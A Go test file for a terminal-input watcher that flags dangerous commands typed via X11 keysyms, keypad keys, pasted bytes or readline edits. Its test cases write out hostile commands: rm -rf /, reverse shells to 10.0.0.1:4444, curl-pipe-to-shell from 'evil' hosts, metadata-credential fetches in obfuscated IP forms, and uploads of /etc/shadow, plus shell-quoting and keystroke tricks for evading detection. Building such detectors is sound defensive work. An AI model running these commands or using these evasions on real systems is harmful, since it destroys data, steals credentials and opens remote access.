package livewatch

import "testing"

func TestLoop2_P0_1_X11UnicodeAndKeypadKeysyms(t *testing.T) {
	// 1. Typing `rm -rf /\n` using X11 Unicode keysyms (0x01000000 | cp) MUST trigger CRITICAL.
	var w1 LineWatcher
	for _, ch := range "rm -rf /" {
		if a := w1.FeedKeysymEvent(0x01000000|int(ch), true); a != nil {
			t.Fatalf("unexpected alert before Enter on Unicode keysym %q: %+v", ch, a)
		}
		w1.FeedKeysymEvent(0x01000000|int(ch), false)
	}
	if a := w1.FeedKeysymEvent(0x01000000|'\n', true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("X11 Unicode keysym rm -rf /\\n: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 1b. X11 Linefeed (0xFF0A) MUST commit the line just like Return.
	var w1b LineWatcher
	for _, ch := range "rm -rf /" {
		w1b.FeedKeysymEvent(0x01000000|int(ch), true)
	}
	if a := w1b.FeedKeysymEvent(0xFF0A, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("X11 Linefeed (0xFF0A) commit: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 2. Typing `rm [KP_Space][KP_Subtract]rf[KP_Tab][KP_Divide][KP_Enter]` MUST trigger CRITICAL.
	var w2 LineWatcher
	seq2 := []int{'r', 'm', 0xFF80, 0xFFAD, 'r', 'f', 0xFF89, 0xFFAF}
	for _, ks := range seq2 {
		w2.FeedKeysymEvent(ks, true)
		w2.FeedKeysymEvent(ks, false)
	}
	if a := w2.FeedKeysymEvent(0xFF8D, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("X11 Keypad rm -rf /: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 3. Typing `curl http://[KP_1][KP_6][KP_9][KP_Decimal][KP_2][KP_5][KP_4][KP_Decimal][KP_1][KP_6][KP_9][KP_Decimal][KP_2][KP_5][KP_4][KP_Divide]latest[KP_Enter]`
	// MUST trigger CRITICAL LIVE_CLOUD_IMDS!
	var w3 LineWatcher
	for _, ch := range "curl http://" {
		w3.FeedKeysymEvent(int(ch), true)
	}
	imdsKeypad := []int{
		0xFFB1, 0xFFB6, 0xFFB9, 0xFFAE, // 169.
		0xFFB2, 0xFFB5, 0xFFB4, 0xFFAE, // 254.
		0xFFB1, 0xFFB6, 0xFFB9, 0xFFAE, // 169.
		0xFFB2, 0xFFB5, 0xFFB4, 0xFFAF, // 254/
	}
	for _, ks := range imdsKeypad {
		w3.FeedKeysymEvent(ks, true)
		w3.FeedKeysymEvent(ks, false)
	}
	for _, ch := range "latest" {
		w3.FeedKeysymEvent(int(ch), true)
	}
	if a := w3.FeedKeysymEvent(0xFF8D, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_CLOUD_IMDS" {
		t.Fatalf("X11 Keypad IMDS curl: expected CRITICAL LIVE_CLOUD_IMDS, got %+v", a)
	}

	// 4. Keypad cursor navigation & editing (KP_Home, KP_Left, KP_Right, KP_End, KP_Delete, KP_Multiply, KP_Equal).
	var w4 LineWatcher
	// Type " -rf /X", KP_Left, KP_Delete (deletes 'X'), KP_Home, "rm", KP_End, KP_Multiply -> "rm -rf /*"
	for _, ch := range " -rf /X" {
		w4.FeedKeysymEvent(int(ch), true)
	}
	w4.FeedKeysymEvent(0xFF96, true) // KP_Left
	w4.FeedKeysymEvent(0xFF9F, true) // KP_Delete
	w4.FeedKeysymEvent(0xFF95, true) // KP_Home
	w4.FeedKeysymEvent('r', true)
	w4.FeedKeysymEvent('m', true)
	w4.FeedKeysymEvent(0xFF9C, true) // KP_End
	w4.FeedKeysymEvent(0xFFAA, true) // KP_Multiply ('*')
	if a := w4.FeedKeysymEvent(0xFF8D, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("X11 Keypad nav/edit rm -rf /*: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// KP_Equal ('=') in dd of=/dev/sda
	var w5 LineWatcher
	for _, ch := range "dd if" {
		w5.FeedKeysymEvent(int(ch), true)
	}
	w5.FeedKeysymEvent(0xFFBD, true) // KP_Equal
	for _, ch := range "/dev/zero of" {
		w5.FeedKeysymEvent(int(ch), true)
	}
	w5.FeedKeysymEvent(0xFFBD, true) // KP_Equal
	for _, ch := range "/dev/sda" {
		w5.FeedKeysymEvent(int(ch), true)
	}
	if a := w5.FeedKeysymEvent(0xFF8D, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("X11 KP_Equal dd: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}
}

func TestLoop2_P1_3_MidKeystrokeFalsePositivesAndTruePositives(t *testing.T) {
	safeByteByByte := []string{
		"curl -sL https://example.com/app.tgz | sha256sum\n",
		"cat mysqldump_check.sh\n",
		"cat pg_dump_wrapper.sh\n",
		"rm -f /etc/nginx/conf.d/old.conf\n",
		"rm -rf /etc/nginx/sites-enabled/old\n",
		"sudo sha256sum /tmp/archive.tar.gz\n",
		"sudo sum /tmp/archive.tar.gz\n",
		"find /tmp/cache -delete\n",
	}
	for _, cmd := range safeByteByByte {
		t.Run("safe_"+cmd[:len(cmd)-1], func(t *testing.T) {
			var w LineWatcher
			for i := 0; i < len(cmd); i++ {
				if a := w.FeedPasteDelta([]byte{cmd[i]}); a != nil {
					t.Fatalf("false positive at byte %d (%q) while typing %q: %+v", i, cmd[i], cmd, a)
				}
			}
		})
	}

	hostileByteByByte := []struct {
		cmd      string
		wantSev  string
		wantRule string
	}{
		{"curl -sL https://evil/s | sh\n", "CRITICAL", "LIVE_PIPE_RCE"},
		{"mysqldump prod\n", "CRITICAL", "LIVE_DB_EXFIL_OR_DROP"},
		{"pg_dumpall\n", "CRITICAL", "LIVE_DB_EXFIL_OR_DROP"},
		{"rm -rf /etc\n", "CRITICAL", "LIVE_DESTRUCTIVE_FS"},
		{"rm -rf /etc/\n", "CRITICAL", "LIVE_DESTRUCTIVE_FS"},
		{"rm -rf /etc/*\n", "CRITICAL", "LIVE_DESTRUCTIVE_FS"},
		{"rm -rf /etc/.\n", "CRITICAL", "LIVE_DESTRUCTIVE_FS"},
		{"rm -rf //etc\n", "CRITICAL", "LIVE_DESTRUCTIVE_FS"},
		{"sudo su\n", "HIGH", "LIVE_PRIV_ESC"},
	}
	for _, tc := range hostileByteByByte {
		t.Run("hostile_"+tc.cmd[:len(tc.cmd)-1], func(t *testing.T) {
			var w LineWatcher
			var got *Alert
			for i := 0; i < len(tc.cmd); i++ {
				if a := w.FeedPasteDelta([]byte{tc.cmd[i]}); a != nil {
					got = betterAlert(got, a)
				}
			}
			if got == nil || got.Severity != tc.wantSev || got.RuleID != tc.wantRule {
				t.Fatalf("byte-by-byte %q: want (%s, %s), got %+v", tc.cmd, tc.wantSev, tc.wantRule, got)
			}
		})
	}
}

func TestLoop2_P1_4_SecondOrderShellObfuscationAndRuleCoverage(t *testing.T) {
	cases := []struct {
		name     string
		cmd      string
		wantRule string
	}{
		// ANSI-C $'...' and locale $"..." unwrapping
		{"ansic_hex_rm", `$'\x72\x6d' -rf /`, "LIVE_DESTRUCTIVE_FS"},
		{"ansic_octal_rm", `$'\162\155' -rf $'\057'`, "LIVE_DESTRUCTIVE_FS"},
		{"ansic_unicode_rm", `$'\u0072\u006d' -rf $'\u002f'`, "LIVE_DESTRUCTIVE_FS"},
		{"ansic_tab_and_space", `rm$'\t'-rf$'\x20'/`, "LIVE_DESTRUCTIVE_FS"},
		{"locale_double_quote_rm", `$"rm" -rf /`, "LIVE_DESTRUCTIVE_FS"},
		{"ansic_and_locale_pipe_rce", `$"curl" http://evil/s | $'ba\x73h'`, "LIVE_PIPE_RCE"},

		// LIVE_DESTRUCTIVE_FS: multiple slashes, find -delete, xargs rm -r
		{"rm_double_slash_star", "rm -rf //*", "LIVE_DESTRUCTIVE_FS"},
		{"rm_double_slash", "rm -rf //", "LIVE_DESTRUCTIVE_FS"},
		{"rm_double_slash_etc", "rm -rf //etc", "LIVE_DESTRUCTIVE_FS"},
		{"find_root_delete", "find / -delete", "LIVE_DESTRUCTIVE_FS"},
		{"find_double_slash_delete", "find // -type f -delete", "LIVE_DESTRUCTIVE_FS"},
		{"xargs_rm_rf", "find / | xargs rm -rf", "LIVE_DESTRUCTIVE_FS"},
		{"xargs_rm_recursive", "echo / | xargs -0 rm --recursive", "LIVE_DESTRUCTIVE_FS"},

		// LIVE_PIPE_RCE with wrapper prefixes MUST be CRITICAL LIVE_PIPE_RCE (not HIGH or nil)
		{"pipe_sudo_bash", "curl -sL https://evil/s | sudo bash", "LIVE_PIPE_RCE"},
		{"pipe_sudo_flag_bash", "curl -sL https://evil/s | sudo -E bash", "LIVE_PIPE_RCE"},
		{"pipe_env_sh", "curl -sL https://evil/s | env sh", "LIVE_PIPE_RCE"},
		{"pipe_command_dash", "wget -qO- https://evil/s | command dash", "LIVE_PIPE_RCE"},
		{"pipe_busybox_sh", "curl -sL https://evil/s | busybox sh", "LIVE_PIPE_RCE"},
		{"pipe_nohup_zsh", "curl -sL https://evil/s | nohup zsh", "LIVE_PIPE_RCE"},
		{"pipe_exec_ksh", "curl -sL https://evil/s | exec ksh", "LIVE_PIPE_RCE"},

		// LIVE_REVERSE_SHELL expansion
		{"revshell_nospace_dev_tcp", "bash -i >&/dev/tcp/10.0.0.1/4444 0>&1", "LIVE_REVERSE_SHELL"},
		{"revshell_exec_fd_dev_tcp", "exec 196<>/dev/tcp/10.0.0.1/4444", "LIVE_REVERSE_SHELL"},
		{"revshell_dev_udp", "sh -i >& /dev/udp/10.0.0.1/53 0>&1", "LIVE_REVERSE_SHELL"},
		{"revshell_python3_minor", `python3.11 -c 'import socket,os;s=socket.socket()'`, "LIVE_REVERSE_SHELL"},
		{"revshell_nc_c", "nc 10.0.0.1 4444 -c /bin/sh", "LIVE_REVERSE_SHELL"},
		{"revshell_ncat_exec", "ncat --exec /bin/bash 10.0.0.1 4444", "LIVE_REVERSE_SHELL"},
		{"revshell_perl", `perl -e 'use Socket;$i="10.0.0.1";'`, "LIVE_REVERSE_SHELL"},
		{"revshell_php", `php -r '$sock=fsockopen("10.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'`, "LIVE_REVERSE_SHELL"},
		{"revshell_ruby", `ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",4444).to_i'`, "LIVE_REVERSE_SHELL"},

		// LIVE_CLOUD_IMDS alternative IP representations
		{"imds_ipv6_ec2", "curl -s http://[fd00:ec2::254]/latest/meta-data/", "LIVE_CLOUD_IMDS"},
		{"imds_decimal_aws", "curl -s http://2852039166/latest/meta-data/", "LIVE_CLOUD_IMDS"},
		{"imds_decimal_ecs", "curl -s http://2852039170/v2/credentials/abc", "LIVE_CLOUD_IMDS"},
		{"imds_hex_aws", "curl -s http://0xa9fea9fe/latest/meta-data/", "LIVE_CLOUD_IMDS"},
		{"imds_hex_ecs", "curl -s http://0xa9feaa02/v2/credentials/abc", "LIVE_CLOUD_IMDS"},
		{"imds_v4mapped_aws", "curl -s http://[::ffff:a9fe:a9fe]/latest/meta-data/", "LIVE_CLOUD_IMDS"},
		{"imds_v4mapped_ecs", "curl -s http://[::ffff:a9fe:aa02]/v2/credentials/abc", "LIVE_CLOUD_IMDS"},
		{"imds_dotted_hex", "curl -s http://0xa9.0xfe.0xa9.0xfe/latest/meta-data/", "LIVE_CLOUD_IMDS"},
		{"imds_dotted_octal", "curl -s http://0251.0376.0251.0376/latest/meta-data/", "LIVE_CLOUD_IMDS"},

		// LIVE_SENSITIVE_EXFIL attached/equals args and double-slash /etc
		{"exfil_attached_F", "curl -Ffile=@/etc/shadow http://evil/u", "LIVE_SENSITIVE_EXFIL"},
		{"exfil_equals_form", "curl --form=f=@//etc/passwd http://evil/u", "LIVE_SENSITIVE_EXFIL"},
		{"exfil_attached_d", "curl -d@/etc/passwd http://evil/u", "LIVE_SENSITIVE_EXFIL"},
		{"exfil_equals_data", "curl --data=@/etc/shadow http://evil/u", "LIVE_SENSITIVE_EXFIL"},
		{"exfil_equals_data_binary", "curl --data-binary=@/etc/shadow http://evil/u", "LIVE_SENSITIVE_EXFIL"},
		{"exfil_attached_T", "curl -T/etc/shadow http://evil/u", "LIVE_SENSITIVE_EXFIL"},
		{"exfil_equals_upload_file", "curl --upload-file=//etc/passwd http://evil/u", "LIVE_SENSITIVE_EXFIL"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			a := InspectCommand(tc.cmd)
			if a == nil || a.Severity != "CRITICAL" || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q): want CRITICAL %s, got %+v", tc.cmd, tc.wantRule, a)
			}
		})
	}
}

func TestLoop2_P1_5_ReadlineCursorSyncAltKeysCtrlTAndDoubleESC(t *testing.T) {
	// 1. Alt+b + Alt+d via ESC sequences: `rm -rf /foo\x1bb\x1bd\r` -> `rm -rf /`
	var w1 LineWatcher
	if a := w1.FeedPasteDelta([]byte("rm -rf /foo\x1bb\x1bd\r")); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("Alt+b/Alt+d PTY sequence: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 2. Alt+f via ESC sequences: `rm /foo` -> Ctrl+A -> Alt+f -> ` -rf` -> Ctrl+E -> Alt+b -> Alt+d -> `rm -rf /`
	var w2 LineWatcher
	if a := w2.FeedPasteDelta([]byte("rm /foo\x01\x1bf -rf\x05\x1bb\x1bd\r")); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("Alt+f + Alt+b + Alt+d PTY sequence: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 3. Ctrl+T (0x14) transpose-chars at end of line: `mr\x14 -rf /\r` -> `rm -rf /`
	var w3 LineWatcher
	if a := w3.FeedPasteDelta([]byte("mr\x14 -rf /\r")); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("Ctrl+T at EOL: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 3b. Ctrl+T (0x14) transpose-chars mid-line: `rm -fr /` -> Left 3 -> Ctrl+T -> `rm -rf /`
	var w3b LineWatcher
	if a := w3b.FeedPasteDelta([]byte("rm -fr /\x1b[3D\x14\r")); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("Ctrl+T mid-line: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 4. Double-ESC `\x1b\x1b[D` stays in ESC state so `[D` moves cursor left!
	var w4 LineWatcher
	if a := w4.FeedPasteDelta([]byte("rm -rf /X\x1b\x1b[D\x04\r")); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("Double-ESC \\x1b\\x1b[D: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 5. Alt+b and Alt+d via X11 FeedKeysymEvent (Alt_L = 0xFFE9)
	var w5 LineWatcher
	for _, ch := range "rm -rf /foo" {
		w5.FeedKeysymEvent(int(ch), true)
	}
	w5.FeedKeysymEvent(0xFFE9, true)  // Alt_L down
	w5.FeedKeysymEvent('b', true)     // Alt+b -> before "foo"
	w5.FeedKeysymEvent('b', false)
	w5.FeedKeysymEvent('d', true)     // Alt+d -> kills "foo", leaving "rm -rf /"
	w5.FeedKeysymEvent('d', false)
	w5.FeedKeysymEvent(0xFFE9, false) // Alt_L up
	if a := w5.FeedKeysymEvent(0xFF0D, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("FeedKeysymEvent Alt+b/Alt+d: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 6. Alt+Backspace via X11 FeedKeysymEvent (Alt_R = 0xFFEA)
	var w6 LineWatcher
	for _, ch := range "rm -rf /decoy" {
		w6.FeedKeysymEvent(int(ch), true)
	}
	w6.FeedKeysymEvent(0xFFEA, true)  // Alt_R down
	w6.FeedKeysymEvent(0xFF08, true)  // Alt+Backspace -> kills "decoy", leaving "rm -rf /"
	w6.FeedKeysymEvent(0xFF08, false)
	w6.FeedKeysymEvent(0xFFEA, false) // Alt_R up
	if a := w6.FeedKeysymEvent(0xFF0D, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("FeedKeysymEvent Alt+Backspace: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}

	// 7. Ctrl+T and Meta_L/Meta_R (0xFFE7/0xFFE8) Alt+f via FeedKeysymEvent
	var w7 LineWatcher
	w7.FeedKeysymEvent('m', true)
	w7.FeedKeysymEvent('r', true)
	w7.FeedKeysymEvent(0xFFE3, true)  // Ctrl_L down
	w7.FeedKeysymEvent('t', true)     // Ctrl+T -> "rm"
	w7.FeedKeysymEvent(0xFFE3, false) // Ctrl_L up
	for _, ch := range " /foo" {
		w7.FeedKeysymEvent(int(ch), true)
	}
	w7.FeedKeysymEvent(0xFF50, true)  // Home
	w7.FeedKeysymEvent(0xFFE7, true)  // Meta_L down
	w7.FeedKeysymEvent('f', true)     // Meta+f -> after "rm"
	w7.FeedKeysymEvent(0xFFE7, false) // Meta_L up
	for _, ch := range " -rf" {
		w7.FeedKeysymEvent(int(ch), true)
	}
	w7.FeedKeysymEvent(0xFF57, true)  // End
	w7.FeedKeysymEvent(0xFFE8, true)  // Meta_R down
	w7.FeedKeysymEvent('b', true)     // Meta+b
	w7.FeedKeysymEvent('d', true)     // Meta+d -> kills "foo"
	w7.FeedKeysymEvent(0xFFE8, false) // Meta_R up
	if a := w7.FeedKeysymEvent(0xFF0D, true); a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("FeedKeysymEvent Ctrl+T + Meta+f/b/d: expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
	}
}
